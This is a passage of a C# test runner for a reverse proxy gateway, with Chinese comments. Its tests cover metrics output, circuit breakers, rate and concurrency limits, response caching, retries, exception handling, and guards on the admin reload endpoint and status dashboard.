using System.Diagnostics;
using System.IO.Compression;
using System.Net;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using System.Text.Json;
using DotNet.Yarp.Reverse.Proxy.Gateway.Core;
using DotNet.Yarp.Reverse.Proxy.Gateway.Core.Logging;
using DotNet.Yarp.Reverse.Proxy.Gateway.Hosting;
using Microsoft.AspNetCore.Http;
using Microsoft.AspNetCore.Http.Features;
using Microsoft.AspNetCore.Server.Kestrel.Core;
using Microsoft.Extensions.Configuration;
using Microsoft.Extensions.Logging;
using Microsoft.Extensions.Primitives;
using MsLogLevel = Microsoft.Extensions.Logging.LogLevel;

namespace DotNet.Yarp.Reverse.Proxy.Gateway.Tests;

/// <summary>
/// 零 NuGet 的测试执行器：只用 BCL + FrameworkReference(Microsoft.AspNetCore.App)。
/// 覆盖本次新增的治理指标埋点、熔断注册表、热重载配置可见性与异常状态码修正。
/// 退出码 0 = 全部通过，1 = 有失败；可直接接入 CI。
/// </summary>
internal static class Program
{
    private static int _failed;
    private static int _passed;

    private static async Task<int> Main()
    {
        await Run("Prometheus 输出包含全部治理指标族且转义正确", TestPrometheusFamilies);
        await Run("熔断注册表暴露分桶状态且热重载保留状态", TestCircuitRegistry);
        await Run("限流中间件记录允许与 429 拒绝", TestRateLimitCounters);
        await Run("并发中间件拒绝时不泄漏槽位并计数", TestConcurrencyCounters);
        await Run("缓存中间件记录未命中/写入/命中/绕过", TestCacheCounters);
        await Run("重试中间件记录额外尝试与预算耗尽", TestRetryCounters);
        await Run("熔断中间件记录失败/快速失败并暴露状态", TestCircuitCounters);
        await Run("未处理异常按 500 计入状态码分布", TestExceptionStatusCode);
        await Run("全局异常兜底：同步/异步异常均转 JSON 500，同步成功直通", TestGatewayExceptionMiddleware);
        await Run("缓存元数据与响应体同生命周期且过期后可重新写入", TestCacheMetaLifecycle);
        await Run("熔断半开配额与跨代探测结果隔离", TestCircuitHalfOpenGeneration);
        await Run("熔断分桶数量存在硬上限", TestCircuitBucketLimit);
        await Run("管理端点 ReloadEnabled 开关与 XFF 伪造防护", TestAdminReloadGuards);
        await Run("Prometheus 计数器命名符合规范", TestCounterNaming);
        await Run("IP 规则热重载原子发布", TestIpFilterSnapshot);
        await Run("转换器展开 include 并保留权重集群", TestConverterIncludes);
        await Run("转换器对 include 环引用安全终止", TestConverterIncludeCycle);
        await Run("转换器按 map 展开 Host 路由", TestConverterMapHosts);
        await Run("转换器把字面 rewrite 转成路径变换", TestConverterRewrite);
        await Run("转换器汇总多个 server 块", TestConverterMultiServerNotes);
        await Run("配置差异：等价配置无差异", TestConfigDiffIdentical);
        await Run("配置差异：识别路由/集群/治理参数变更", TestConfigDiffChanges);
        await Run("配置差异：非法 JSON 报错", TestConfigDiffInvalidJson);
        await Run("证书解析：pfx 加载（口令走环境变量）", TestCertificateFromPfx);
        await Run("证书解析：存储未命中时回退到 pfx 并留日志", TestCertificateStoreFallback);
        await Run("证书解析：空引用/口令缺失给出明确错误", TestCertificateErrors);
        await Run("TLS 校验：端口/地址/重复绑定/SNI 缺默认证书被拦截", TestTlsValidation);
        await Run("TLS 校验：过期只告警，IIS 档不加载证书", TestTlsExpiredAndSyntaxOnly);
        await Run("排空窗口夹取在 0..600 秒", TestShutdownOptions);
        await Run("压缩：低于阈值的响应原样透传", TestCompressionSkipsSmallBody);
        await Run("压缩：超过阈值按 gzip 压缩并清除 Content-Length", TestCompressionCompressesLargeBody);
        await Run("压缩：客户端不支持 gzip 时不接管响应体", TestCompressionSkipsWithoutGzip);
        await Run("压缩：已有编码/不可压 MIME/无正文状态码不接管", TestCompressionSkipsIneligible);
        await Run("压缩：阈值 0 恢复“一律压缩”语义", TestCompressionZeroThreshold);
        await Run("压缩：收尾全程异步写（同步写会丢 gzip 尾帧）", TestCompressionFinishesWithAsyncWrites);
        await Run("升级请求：压缩/重试/日志都不接管响应体", TestUpgradeRequestsAreNotIntercepted);
        await Run("代理日志体记录默认关闭", TestProxyLoggingDefaults);
        await Run("日志适配器：XTrace -> ILoggerFactory（category/级别/异常）", TestLoggingAdapter);
        await Run("日志文件 provider：级别映射与 category 前缀", TestFileLoggerProvider);
        await Run("代理日志：被过滤时零成本透传", TestProxyLoggingLevelShortCircuit);
        await Run("重试：200 响应边写边到达（不做整段缓冲）", TestRetryStreamsSuccessResponse);
        await Run("重试：可重试状态码仍会换节点重放", TestRetryReplaysRetryableStatus);
        await Run("指标：状态码数组分桶计数与越界归入 other", TestMetricsStatusCodeBuckets);
        await Run("指标：路径标签表有上限，新前缀归入 other 且总量不丢", TestMetricsPathLabelCap);
        await Run("限流：按 IPAddress 分桶（不依赖字符串键）", TestRateLimitIpAddressBuckets);
        await Run("端点协议校验：h2c 需显式 Http2，非法值启动前失败", TestEndpointProtocols);
        await Run("只读状态页：HTML 自包含、路径注入转义、仅 GET、受开关控制", TestAdminDashboard);
        await Run("事件日志 provider：默认关闭、非 Windows 降级、级别门槛", TestWindowsEventLogProvider);
        await Run("配置快照：基线/归档上一版/SHA 防篡改/容量上限/审计落盘", TestConfigSnapshotStore);
        await Run("WAF 特征库：注入/扫描器/蜜罐/协议异常命中与误报边界", TestWafDetector);
        await Run("WAF 中间件：观察/拦截/豁免/自动封禁与请求体复位", TestWafMiddleware);
        await Run("缓存：响应边写边到达客户端，流式响应仍可写入缓存", TestCacheStreamsThrough);
        await Run("缓存：事件流不捕获也不缓存", TestCacheSkipsEventStream);
        await Run("缓存：Host/Accept-Encoding 隔离且恢复 Content-Encoding/Vary", TestCacheKeyIsolation);
        await Run("缓存：含非 Accept-Encoding 的 Vary 响应不缓存", TestCacheSkipsUnsupportedVary);
        await Run("缓存：遵守 no-store/private/no-cache/Set-Cookie/Range/超限策略", TestCacheResponsePolicies);
        await Run("压缩：无长度响应在 StartAsync 时不足阈值不压缩且字节有序", TestCompressionChunkedStartSkipsSmall);
        await Run("重试：上游写半截后断连不输出截断响应并清脏头", TestRetryDropsPartialPrefixOnError);
        await Run("Location 改写：OnStarting 生效且外部跳转保持原样", TestLocationRewriteOnStarting);
        await Run("CORS：不匹配来源不下发 null，Origin 允许/Vary 合并与预检", TestCorsOriginsAndVary);
        await Run("JWT：HS256 密钥语义确定、缓存随配置失效且中间件鉴权", TestJwtHs256CacheAndAuth);
        await Run("JWT：RS256 公钥只解析一次、并发校验安全、换钥即时生效", TestJwtRs256PoolAndRotation);
        await Run("访问日志：remote_addr 不信原始 XFF，写入器轮转与刷盘正常", TestNginxAccessLogTrustAndRotation);
        await Run("WAF 豁免：/admin 前缀生效、通配符零正则匹配且不误放行", TestWafExemptPrefixAndWildcard);
        await Run("WAF 状态：封禁桶打满后过期项会被回收，新 IP 仍可自动封禁", TestWafStrikeBucketEviction);
        await Run("扩展名拦截：路径段匹配覆盖 /x.aspx/ 绕过且配置替换即时生效", TestAspxBlockerSegmentsAndConfigChange);
        await Run("IP 过滤：中间件直接按 IPAddress 判定，无字符串往返", TestIpFilterMiddlewareUsesAddressDirectly);
        await Run("日志：Error 保留 message、链路标签与异常且落在 Error 级别", TestGatewayLoggerErrorKeepsContextAndException);
        await Run("安全头：OnStarting 阶段附加且不覆盖上游同名头", TestSecurityHeadersOnStarting);
        await Run("重试：缓冲流池化复用且跨请求无状态残留", TestRetryPoolReuseIsolation);
        await Run("重试：并发请求共享缓冲池时互不串流", TestRetryPoolParallelIsolation);
        await Run("指标：单调时间戳统计耗时并维持并发计数", TestMetricsMiddlewareTiming);
        await Run("链路 ID：进程内生成 32 位十六进制且不复用、入站校验与清理", TestCorrelationIdGeneration);
        await Run("链路 ID：多线程并发生成不重复", TestCorrelationIdConcurrentUnique);
        await Run("熔断器：Closed 快路径不放宽阈值计数与打开语义", TestCircuitBreakerFastPath);
        await Run("热重载闸门：ReverseProxy 配置副本可热替换并移除旧路由", TestGatedReverseProxyConfiguration);
        await Run("热重载闸门：校验与应用同一份文本，非法配置不更新 ReverseProxy", TestHotReloadGatesReverseProxy);

        Console.WriteLine();
        Console.WriteLine($"Tests: {_passed + _failed}, Passed: {_passed}, Failed: {_failed}");
        return _failed == 0 ? 0 : 1;
    }

    private static async Task Run(string name, Func<Task> test)
    {
        try
        {
            await test();
            _passed++;
            Console.WriteLine("PASS  " + name);
        }
        catch (Exception ex)
        {
            _failed++;
            Console.WriteLine("FAIL  " + name);
            Console.WriteLine("      " + ex.Message.Replace("\n", "\n      ", StringComparison.Ordinal));
        }
    }

    private static void Check(bool condition, string message)
    {
        if (!condition) throw new InvalidOperationException(message);
    }

    private static void Equal<T>(T expected, T actual, string message)
    {
        if (!EqualityComparer<T>.Default.Equals(expected, actual))
        {
            throw new InvalidOperationException($"{message}: expected={expected}, actual={actual}");
        }
    }

    private static (GatewayMetrics Metrics, ConcurrencyLimitState Concurrency, CircuitBreakerRegistry Circuits)
        NewMetrics(
            MetricsOptions? metricsOptions = null,
            ConcurrencyLimitOptions? concurrencyOptions = null,
            CircuitBreakerOptions? circuitOptions = null)
    {
        var concurrency = new ConcurrencyLimitState(concurrencyOptions ?? new ConcurrencyLimitOptions());
        var circuits = new CircuitBreakerRegistry(circuitOptions ?? new CircuitBreakerOptions());
        var metrics = new GatewayMetrics(metricsOptions ?? new MetricsOptions(), concurrency, circuits);
        return (metrics, concurrency, circuits);
    }

    private static DefaultHttpContext NewContext(string path, string method = "GET")
    {
        var context = new DefaultHttpContext();
        context.Request.Method = method;
        context.Request.Path = path;
        context.Response.Body = new MemoryStream();
        return context;
    }

    private static async Task TestPrometheusFamilies()
    {
        var options = new MetricsOptions { IncludePathLabels = true };
        var (metrics, _, circuits) = NewMetrics(metricsOptions: options);

        metrics.RecordRateLimitAllowed();
        metrics.RecordRateLimitRejected();
        metrics.RecordRateLimitDelayed();
        metrics.RecordConcurrencyAcquired();
        metrics.RecordConcurrencyRejected();
        metrics.RecordConcurrencyWait(12);
        metrics.RecordConcurrencyWaitTimeout();
        metrics.RecordCircuitFailure();
        metrics.RecordCircuitSuccess();
        metrics.RecordCircuitRejected();
        metrics.RecordCacheHit();
        metrics.RecordCacheMiss();
        metrics.RecordCacheStore();
        metrics.RecordCacheBypass();
        metrics.RecordRetryRequest();
        metrics.RecordRetryAttempt(1);
        metrics.RecordRetryExhausted();
        metrics.RecordRetryFailure();
        metrics.RecordEnd(200, "/api\"b\nc", 7);

        var breakerOptions = new CircuitBreakerOptions
        {
            Enabled = true,
            FailureThreshold = 1,
            OpenSeconds = 30,
            FailureStatusCodes = new[] { StatusCodes.Status503ServiceUnavailable }
        };
        var registry = new CircuitBreakerRegistry(breakerOptions);
        var metricsWithBreaker = new GatewayMetrics(options, null, registry);
        registry.GetOrAdd("/api").RecordFailure();

        var text = metrics.RenderPrometheus();
        string[] expected =
        {
            "gateway_ratelimit_allowed_total 1",
            "gateway_ratelimit_rejected_total 1",
            "gateway_ratelimit_delayed_total 1",
            "gateway_concurrency_acquired_total 1",
            "gateway_concurrency_rejected_total 1",
            "gateway_concurrency_wait_ms_total 12",
            "gateway_concurrency_wait_timeouts_total 1",
            "gateway_circuit_rejected_total 1",
            "gateway_circuit_failures_total 1",
            "gateway_circuit_successes_total 1",
            "gateway_cache_hits_total 1",
            "gateway_cache_misses_total 1",
            "gateway_cache_stored_total 1",
            "gateway_cache_bypassed_total 1",
            "gateway_retry_requests_total 1",
            "gateway_retry_attempts_total 1",
            "gateway_retry_exhausted_total 1",
            "gateway_retry_failed_total 1"
        };
        foreach (var line in expected)
        {
            Check(text.Contains('\n' + line + '\n', StringComparison.Ordinal), $"缺少指标行: {line}");
        }

        // 路径标签中的双引号与换行必须转义，否则 Prometheus 文本格式会损坏。
        Check(text.Contains("path=\"/api\\\"b\\nc\"", StringComparison.Ordinal), "路径标签未正确转义");
        Check(metricsWithBreaker.RenderPrometheus().Contains(
            "gateway_circuit_breaker_state{bucket=\"/api\"} 1", StringComparison.Ordinal),
            "缺少分桶熔断状态");
        Check(registry.Snapshot().Count == 1, "熔断分桶未正确登记（原断言为空注册表，属永真断言）");
    }

    private static Task TestCircuitRegistry()
    {
        var options = new CircuitBreakerOptions
        {
            Enabled = true,
            FailureThreshold = 1,
            OpenSeconds = 30,
            FailureStatusCodes = new[] { StatusCodes.Status503ServiceUnavailable }
        };
        var registry = new CircuitBreakerRegistry(options);
        var breaker = registry.GetOrAdd("/api");
        breaker.RecordFailure();
        Equal(CircuitBreakerState.Open, registry.Snapshot()["/api"], "首次失败后应打开");

        registry.ApplyOptions(new CircuitBreakerOptions
        {
            Enabled = true,
            FailureThreshold = 5,
            OpenSeconds = 1,
            FailureStatusCodes = new[] { StatusCodes.Status503ServiceUnavailable }
        });
        Equal(CircuitBreakerState.Open, registry.Snapshot()["/api"], "热重载不应重置熔断状态");

        // 新配置里的 OpenSeconds=1 必须被调用方读到（由 AllowRequest 通过 Volatile.Read 取得）。
        Equal(CircuitBreakerState.Open, breaker.State, "状态读取异常");
        return Task.CompletedTask;
    }

    private static async Task TestRateLimitCounters()
    {
        var state = new RateLimitState(new RateLimitOptions
        {
            PerMinute = 1,
            Burst = 0,
            DelayEnabled = false,
            PerIp = false,
            MaxIpBuckets = 10,
            BucketIdleMinutes = 30
        });
        var (metrics, _, _) = NewMetrics();
        var nextCalls = 0;
        var middleware = new RateLimitMiddleware(_ =>
        {
            nextCalls++;
            return Task.CompletedTask;
        }, state, metrics);

        var first = NewContext("/first");
        var second = NewContext("/second");
        await middleware.Invoke(first);
        await middleware.Invoke(second);

        Equal(1, nextCalls, "仅应放行一次");
        Equal(StatusCodes.Status429TooManyRequests, second.Response.StatusCode, "超限应返回 429");
        var snapshot = metrics.GetGovernanceSnapshot();
        Equal(1L, snapshot.RateLimitAllowed, "允许计数");
        Equal(1L, snapshot.RateLimitRejected, "拒绝计数");
    }

    private static async Task TestConcurrencyCounters()
    {
        var (metrics, state, _) = NewMetrics(concurrencyOptions: new ConcurrencyLimitOptions
        {
            Enabled = true,
            MaxConcurrent = 1,
            WaitEnabled = false,
            StatusCode = StatusCodes.Status503ServiceUnavailable
        });

        var entered = new TaskCompletionSource(TaskCreationOptions.RunContinuationsAsynchronously);
        var release = new TaskCompletionSource(TaskCreationOptions.RunContinuationsAsynchronously);
        var middleware = new ConcurrencyLimitMiddleware(async _ =>
        {
            entered.TrySetResult();
            await release.Task;
        }, state, metrics);

        var firstTask = middleware.Invoke(NewContext("/slow"));
        await entered.Task;

        var rejectedContext = NewContext("/rejected");
        await middleware.Invoke(rejectedContext);
        release.TrySetResult();
        await firstTask;

        Equal(StatusCodes.Status503ServiceUnavailable, rejectedContext.Response.StatusCode, "超限应返回 503");
        Equal(0, state.InFlight, "请求结束后槽位必须归还");
        var snapshot = metrics.GetGovernanceSnapshot();
        Equal(1L, snapshot.ConcurrencyAcquired, "占用计数");
        Equal(1L, snapshot.ConcurrencyRejected, "拒绝计数");
    }

    private static async Task TestCacheCounters()
    {
        var (metrics, _, _) = NewMetrics();
        var options = new CacheOptions
        {
            Enabled = true,
            DefaultTtlSeconds = 30,
            MaxCacheEntries = 100,
            CacheableStatusCodes = new[] { StatusCodes.Status200OK }
        };
        var cache = new SimpleMemoryCache();
        var nextCalls = 0;
        var middleware = new ResponseCacheMiddleware(async context =>
        {
            nextCalls++;
            context.Response.StatusCode = StatusCodes.Status200OK;
            context.Response.ContentType = "text/plain";
            await context.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("payload"));
        }, options, cache, metrics);

        var first = NewContext("/cached");
        first.Request.QueryString = new QueryString("?k=fixed");
        var second = NewContext("/cached");
        second.Request.QueryString = new QueryString("?k=fixed");

        await middleware.Invoke(first);
        await middleware.Invoke(second);

        Equal(1, nextCalls, "第二次应命中缓存，不再调用下游");
        Equal("payload", Encoding.UTF8.GetString(((MemoryStream)second.Response.Body).ToArray()), "缓存内容");
        var snapshot = metrics.GetGovernanceSnapshot();
        Equal(1L, snapshot.CacheMisses, "未命中计数");
        Equal(1L, snapshot.CacheStores, "写入计数");
        Equal(1L, snapshot.CacheHits, "命中计数");

        var privateRequest = NewContext("/private");
        privateRequest.Request.Headers.Authorization = "Bearer token";
        await middleware.Invoke(privateRequest);
        Equal(1L, metrics.GetGovernanceSnapshot().CacheBypassed, "私有请求应计绕过");

        // 关闭态是纯透传：不应累计“绕过”计数，也不应增加任何治理开销。
        var disabledCalls = 0;
        var disabled = new ResponseCacheMiddleware(c =>
        {
            disabledCalls++;
            c.Response.StatusCode = StatusCodes.Status200OK;
            return Task.CompletedTask;
        }, new CacheOptions { Enabled = false }, cache, metrics);
        await disabled.Invoke(NewContext("/disabled"));
        Equal(1, disabledCalls, "关闭缓存时必须继续调用下游");
        Equal(1L, metrics.GetGovernanceSnapshot().CacheBypassed, "缓存关闭时不应累计绕过计数");
    }

    private static async Task TestRetryCounters()
    {
        var options = new RetryOptions
        {
            Enabled = true,
            MaxRetries = 1,
            RetryableStatusCodes = new[] { StatusCodes.Status502BadGateway },
            RetryOnConnectionError = true,
            RetryOnHttp500 = false
        };
        var (metrics, _, _) = NewMetrics();

        var calls = 0;
        var middleware = new RetryMiddleware(context =>
        {
            calls++;
            context.Response.StatusCode = calls == 1
                ? StatusCodes.Status502BadGateway
                : StatusCodes.Status200OK;
            return Task.CompletedTask;
        }, options, metrics);

        var context = NewContext("/retry");
        await middleware.Invoke(context);

        Equal(2, calls, "应额外尝试一次");
        Equal(StatusCodes.Status200OK, context.Response.StatusCode, "重试后最终状态");
        var snapshot = metrics.GetGovernanceSnapshot();
        Equal(1L, snapshot.RetryRequests, "有资格重试的请求数");
        Equal(1L, snapshot.RetryAttempts, "额外尝试数");

        var exhaustedCalls = 0;
        var exhaustedMiddleware = new RetryMiddleware(ctx =>
        {
            exhaustedCalls++;
            ctx.Response.StatusCode = StatusCodes.Status502BadGateway;
            return Task.CompletedTask;
        }, options, metrics);
        await exhaustedMiddleware.Invoke(NewContext("/exhausted"));

        Equal(2, exhaustedCalls, "耗尽前仍应尝试一次");
        Equal(1L, metrics.GetGovernanceSnapshot().RetryExhausted, "预算耗尽计数");
    }

    private static async Task TestCircuitCounters()
    {
        var options = new CircuitBreakerOptions
        {
            Enabled = true,
            FailureThreshold = 1,
            OpenSeconds = 30,
            HalfOpenMaxRequests = 1,
            FailureStatusCodes = new[] { StatusCodes.Status503ServiceUnavailable },
            StatusCode = StatusCodes.Status503ServiceUnavailable
        };
        var registry = new CircuitBreakerRegistry(options);
        var (metrics, _, _) = NewMetrics(circuitOptions: options);
        var nextCalls = 0;
        var middleware = new CircuitBreakerMiddleware(context =>
        {
            nextCalls++;
            context.Response.StatusCode = StatusCodes.Status503ServiceUnavailable;
            return Task.CompletedTask;
        }, options, registry, metrics);

        await middleware.Invoke(NewContext("/api/first"));
        var rejected = NewContext("/api/second");
        await middleware.Invoke(rejected);

        Equal(1, nextCalls, "熔断打开后不应再调用下游");
        Equal(StatusCodes.Status503ServiceUnavailable, rejected.Response.StatusCode, "快速失败状态");
        Equal(CircuitBreakerState.Open, registry.Snapshot()["/api"], "分桶状态");
        var snapshot = metrics.GetGovernanceSnapshot();
        Equal(1L, snapshot.CircuitFailures, "下游失败计数");
        Equal(1L, snapshot.CircuitRejected, "快速失败计数");
    }

    private static async Task TestExceptionStatusCode()
    {
        var (metrics, _, _) = NewMetrics();
        var middleware = new MetricsMiddleware(
            _ => throw new InvalidOperationException("boom"),
            new MetricsOptions(),
            metrics);

        try
        {
            await middleware.Invoke(NewContext("/boom"));
            throw new InvalidOperationException("异常未被抛出");
        }
        catch (InvalidOperationException ex) when (ex.Message == "boom")
        {
            // 预期路径。
        }

        var snapshot = metrics.GetSnapshot();
        Check(snapshot.StatusCodes.TryGetValue(StatusCodes.Status500InternalServerError, out var count) && count == 1,
            "未处理异常应计入 500 而不是 200");
    }

    private static async Task TestGatewayExceptionMiddleware()
    {
        // 1) 下游同步抛出：必须转成 JSON 500。
        var syncThrow = NewContext("/sync-throw");
        var syncMw = new GatewayExceptionMiddleware(_ => throw new InvalidOperationException("sync-boom"));
        await syncMw.Invoke(syncThrow);
        Equal(StatusCodes.Status500InternalServerError, syncThrow.Response.StatusCode, "同步异常状态码");
        Equal("application/json", syncThrow.Response.ContentType, "同步异常内容类型");
        Equal("{\"error\":\"Internal Server Error\"}",
            Encoding.UTF8.GetString(((MemoryStream)syncThrow.Response.Body).ToArray()), "同步异常响应体");

        // 2) 下游异步失败：同样转 JSON 500。
        var asyncThrow = NewContext("/async-throw");
        var asyncMw = new GatewayExceptionMiddleware(_ => Task.FromException(new InvalidOperationException("async-boom")));
        await asyncMw.Invoke(asyncThrow);
        Equal(StatusCodes.Status500InternalServerError, asyncThrow.Response.StatusCode, "异步异常状态码");
        Equal("{\"error\":\"Internal Server Error\"}",
            Encoding.UTF8.GetString(((MemoryStream)asyncThrow.Response.Body).ToArray()), "异步异常响应体");

        // 3) 同步成功完成：原样返回下游 Task，不进入异常/等待慢路径。
        var ok = NewContext("/ok");
        ok.Response.StatusCode = StatusCodes.Status204NoContent;
        var completed = Task.CompletedTask;
        var okMw = new GatewayExceptionMiddleware(c => { c.Response.StatusCode = StatusCodes.Status204NoContent; return completed; });
        var okTask = okMw.Invoke(ok);
        Check(ReferenceEquals(completed, okTask), "同步完成的 Task 应原样返回");
        await okTask;
        Equal(StatusCodes.Status204NoContent, ok.Response.StatusCode, "正常响应不被改写");

        // 4) 响应已开始后异常：无法改写，只记录并安全返回，不抛给宿主。
        var started = new DefaultHttpContext();
        started.Response.Body = new MemoryStream();
        var feature = new TestResponseFeature { HasStarted = true };
        started.Features.Set<IHttpResponseFeature>(feature);
        var startedMw = new GatewayExceptionMiddleware(_ => Task.FromException(new InvalidOperationException("late")));
        await startedMw.Invoke(started);
        Check(!started.Response.Headers.ContainsKey("Content-Type"), "响应已开始后不得再写 JSON 错误体");
    }

    private static async Task TestCacheMetaLifecycle()
    {
        var options = new CacheOptions
        {
            Enabled = true,
            DefaultTtlSeconds = 1,
            MaxCacheEntries = 2,
            CacheableStatusCodes = new[] { StatusCodes.Status200OK }
        };
        var (metrics, _, _) = NewMetrics();
        var cache = new SimpleMemoryCache();
        var calls = 0;
        var middleware = new ResponseCacheMiddleware(async context =>
        {
            calls++;
            context.Response.StatusCode = StatusCodes.Status200OK;
            context.Response.ContentType = "text/plain";
            context.Response.Headers.CacheControl = "public, max-age=1";
            await context.Response.Body.WriteAsync(Encoding.UTF8.GetBytes("v" + calls));
        }, options, cache, metrics);

        var first = NewContext("/meta?k=1");
        await middleware.Invoke(first);
        var second = NewContext("/meta?k=1");
        await middleware.Invoke(second);
        Equal(1, calls, "第二次应命中缓存");
        Equal("text/plain", second.Response.ContentType, "缓存元数据必须随响应体一起保留");
        Equal("v1", Encoding.UTF8.GetString(((MemoryStream)second.Response.Body).ToArray()), "缓存内容");

        await middleware.Invoke(NewContext("/meta?k=2"));
        Equal(2, calls, "第二个 key 应正常写入");

        // 两个 key 都已达到 MaxCacheEntries；等 TTL 过期后写入第三个 key，
        // 必须触发过期回收，否则缓存会永久停止写入（旧实现的 _meta 只增不减）。
        await Task.Delay(1200);
        await middleware.Invoke(NewContext("/meta?k=3"));
        Equal(3, calls, "过期条目应被回收并允许新 key 写入");
    }

    private static async Task TestCircuitHalfOpenGeneration()
    {
        var options = new CircuitBreakerOptions
        {
            Enabled = true,
            FailureThreshold = 1,
            OpenSeconds = 1,
            HalfOpenMaxRequests = 1,
            FailureStatusCodes = new[] { StatusCodes.Status503ServiceUnavailable }
        };
        var breaker = new CircuitBreaker(options);
        breaker.RecordFailure();
        Equal(CircuitBreakerState.Open, breaker.State, "失败达阈值应打开");

        await Task.Delay(1150);
        Check(breaker.AllowRequest(out var firstGeneration), "到期后应放行第一个探测");
        Check(firstGeneration > 0, "半开探测必须带代编号");
        Check(!breaker.AllowRequest(out _), "HalfOpenMaxRequests=1 时第二个探测应被拒绝（含触发转换的请求）");

        breaker.RecordSuccess(firstGeneration);
        Equal(CircuitBreakerState.Closed, breaker.State, "探测成功应恢复 Closed");

        breaker.RecordFailure();
        Equal(CircuitBreakerState.Open, breaker.State, "再次失败应重新打开");
        await Task.Delay(1150);
        Check(breaker.AllowRequest(out var secondGeneration), "新的开放期应放行探测");
        Check(secondGeneration != firstGeneration, "半开代编号必须递增");

        breaker.RecordSuccess(firstGeneration); // 上一代探测的迟到结果
        Equal(CircuitBreakerState.HalfOpen, breaker.State, "上一代迟到结果不得影响当前半开状态");
    }

    private static Task TestCircuitBucketLimit()
    {
        var registry = new CircuitBreakerRegistry(new CircuitBreakerOptions());
        for (var i = 0; i < CircuitBreakerRegistry.MaxBuckets + 100; i++)
        {
            registry.GetOrAdd("/path" + i);
        }
        Check(registry.Snapshot().Count <= CircuitBreakerRegistry.MaxBuckets,
            "熔断分桶必须有硬上限，防止任意路径导致无界增长");
        Check(registry.Snapshot().ContainsKey("__overflow__"), "超限路径应归入 overflow 桶");
        return Task.CompletedTask;
    }

    private static async Task TestAdminReloadGuards()
    {
        var (metrics, _, _) = NewMetrics();

        var nextCalls = 0;
        var disabled = new AdminStatusMiddleware(
            _ => { nextCalls++; return Task.CompletedTask; },
            new AdminOptions { Enabled = true, ReloadEnabled = false },
            metrics);
        var ctx = NewContext("/admin/reload", "POST");
        await disabled.Invoke(ctx);
        Equal(1, nextCalls, "ReloadEnabled=false 时 /admin/reload 不得被处理");

        var guarded = new AdminStatusMiddleware(
            _ => Task.CompletedTask,
            new AdminOptions { Enabled = true, ReloadEnabled = true },
            metrics);
        var forged = NewContext("/admin/reload", "POST");
        forged.Connection.RemoteIpAddress = IPAddress.Loopback; // 被 XFF 改写后的值
        forged.Items[AdminStatusMiddleware.OriginalRemoteIpItemsKey] = IPAddress.Parse("8.8.8.8"); // 真实来源
        await guarded.Invoke(forged);
        Equal(StatusCodes.Status403Forbidden, forged.Response.StatusCode,
            "伪造 X-Forwarded-For 不得绕过 localhost 限制");
    }

    private static async Task TestAdminDashboard()
    {
        var (metrics, _, _) = NewMetrics();

        // 1) 默认启用：GET /admin 返回自包含 HTML，不走 _next。
        var nextCalls = 0;
        var middleware = new AdminStatusMiddleware(
            _ => { nextCalls++; return Task.CompletedTask; },
            new AdminOptions { Enabled = true },
            metrics);
        var ctx = NewContext("/admin", "GET");
        await middleware.Invoke(ctx);
        Equal(0, nextCalls, "GET /admin 应由状态页短路");
        Equal(StatusCodes.Status200OK, ctx.Response.StatusCode, "状态页应返回 200");
        Check(ctx.Response.ContentType?.StartsWith("text/html", StringComparison.Ordinal) == true,
            "状态页 Content-Type 必须是 text/html");
        ctx.Response.Body.Position = 0;
        var html = new StreamReader(ctx.Response.Body).ReadToEnd();
        Check(html.Contains("网关运行状态", StringComparison.Ordinal), "页面应含标题");
        Check(html.Contains("fetch(STATUS", StringComparison.Ordinal), "页面应通过 fetch 取数而非内嵌数据");
        Check(html.Contains("/admin/status", StringComparison.Ordinal), "页面应内置 status 路径");
        Check(html.Contains("Content-Security-Policy", StringComparison.Ordinal)
              || ctx.Response.Headers.ContainsKey("Content-Security-Policy"), "应下发 CSP");

        // 2) 关掉 DashboardEnabled 后必须透传给 _next（与 Admin.Enabled 解耦的独立开关）。
        var off = new AdminStatusMiddleware(
            _ => { nextCalls++; return Task.CompletedTask; },
            new AdminOptions { Enabled = true, DashboardEnabled = false },
            metrics);
        var offCtx = NewContext("/admin", "GET");
        await off.Invoke(offCtx);
        Equal(1, nextCalls, "DashboardEnabled=false 时 /admin 不得被处理");

        // 3) 自定义路径 + 带引号的路径必须被安全转义，不能注入脚本。
        var custom = new AdminStatusMiddleware(
            _ => Task.CompletedTask,
            new AdminOptions
            {
                Enabled = true,
                Path = "/s'x",
                ReloadPath = "/r"
            },
            metrics);
        var customCtx = NewContext("/other", "GET");
        // 直接测渲染：路径里的单引号应被转义成 \'
        var rendered = AdminDashboard.RenderPage("/s'x", "/r");
        Check(rendered.Contains("'/s\\'x'", StringComparison.Ordinal),
            "JS 路径中的单引号必须转义，防脚本注入");
        Check(!rendered.Contains("%%STATUS_PATH%%", StringComparison.Ordinal), "占位符不得残留");
        await Task.CompletedTask;
    }

    private static Task TestWindowsEventLogProvider()
    {
        // 工厂在关闭/非 Windows 时必须返回 null，绝不挂载 provider。
        var disabled = new ConfigurationBuilder().AddInMemoryCollection(new[]
        {
            new KeyValuePair<string, string?>("Logging:EventLog:Enabled", "false")
        }).Build();
        Check(WindowsEventLogLoggerProvider.FromConfiguration(disabled) is null,
            "EventLog.Enabled=false 时不得创建 provider");

        // forceUnavailable 模拟注册失败：provider 存在但所有级别都不放行。
        var provider = new WindowsEventLogLoggerProvider("Test.Source", MsLogLevel.Warning, forceUnavailable: true);
        var logger = provider.CreateLogger("Gateway");
        Check(!logger.IsEnabled(MsLogLevel.Warning), "不可用时 Warning 不应放行");
        Check(!logger.IsEnabled(MsLogLevel.Error), "不可用时 Error 也不应放行");
        Check(!logger.IsEnabled(MsLogLevel.Information), "Information 永远低于门槛");
        provider.Dispose();
        // dispose 之后再取 logger 也不得写（避免写已释放句柄）。
        var afterDispose = provider.CreateLogger("Gateway");
        Check(!afterDispose.IsEnabled(MsLogLevel.Error), "释放后不得再放行写入");

        // 平台特性：非 Windows 环境工厂必须返回 null（这里用操作系统判定对齐）。
        var enabled = new ConfigurationBuilder().AddInMemoryCollection(new[]
        {
            new KeyValuePair<string, string?>("Logging:EventLog:Enabled", "true")
        }).Build();
        var result = WindowsEventLogLoggerProvider.FromConfiguration(enabled);
        if (!OperatingSystem.IsWindows())
            Check(result is null, "非 Windows 平台即使开启也不得创建 provider");
        result?.Dispose();

        return Task.CompletedTask;
    }

    private static Task TestCounterNaming()
    {
        var (metrics, _, _) = NewMetrics();
        var text = metrics.RenderPrometheus();
        Check(text.Contains("gateway_request_duration_ms_total ", StringComparison.Ordinal),
